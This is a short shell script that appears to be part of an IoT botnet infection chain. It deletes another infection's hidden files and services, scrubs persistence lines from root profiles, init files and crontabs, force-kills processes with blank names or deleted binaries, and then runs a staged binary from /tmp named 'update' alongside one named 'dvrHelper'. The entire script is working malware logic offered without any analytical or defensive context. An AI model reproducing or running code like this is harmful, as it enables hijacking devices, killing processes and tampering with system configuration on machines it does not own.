#!/bin/sh
cd /tmp
rm -f /usr/bin/.kworkd /usr/sbin/.kworkd /var/tmp/.kworkd /tmp/.kworkd /.kworkd /usr/bin/.kworkd.sh /usr/sbin/.kworkd.sh /var/tmp/.kworkd.sh /tmp/.kworkd.sh /.kworkd.sh /etc/init.d/.kworkd /etc/rc.d/.kworkd /etc/cron.d/.kworkd /etc/systemd/system/.kworkd.service /etc/systemd/system/nbot.service /etc/profile.d/nbot.sh 2>/dev/null
for f in /etc/inittab /etc/rc.local /etc/rc.d/rc.local /etc/profile /etc/bash.bashrc /root/.profile /root/.bashrc /var/spool/cron/crontabs/root /var/spool/cron/root /etc/crontabs/root; do [ -f "$f" ] || continue; if grep -q "# nbot-persist\|\.kworkd" "$f" 2>/dev/null; then grep -v "# nbot-persist\|\.kworkd" "$f" > "$f.tmp" 2>/dev/null && mv "$f.tmp" "$f" 2>/dev/null; fi; done
for p in /proc/[0-9]*; do pid=${p##*/}; c=$(cat $p/comm 2>/dev/null); if [ "$c" = " " ] || [ -z "$(printf "%s" "$c" | tr -d "[:space:]")" ]; then kill -9 $pid 2>/dev/null; continue; fi; if grep -q "(deleted)" $p/maps 2>/dev/null; then kill -9 $pid 2>/dev/null; fi; done
sleep 2
chmod 777 /tmp/update /tmp/dvrHelper 2>/dev/null
/tmp/update
chmod 777 /tmp/dvrHelper 2>/dev/null
chmod 644 /tmp/dvrHelper
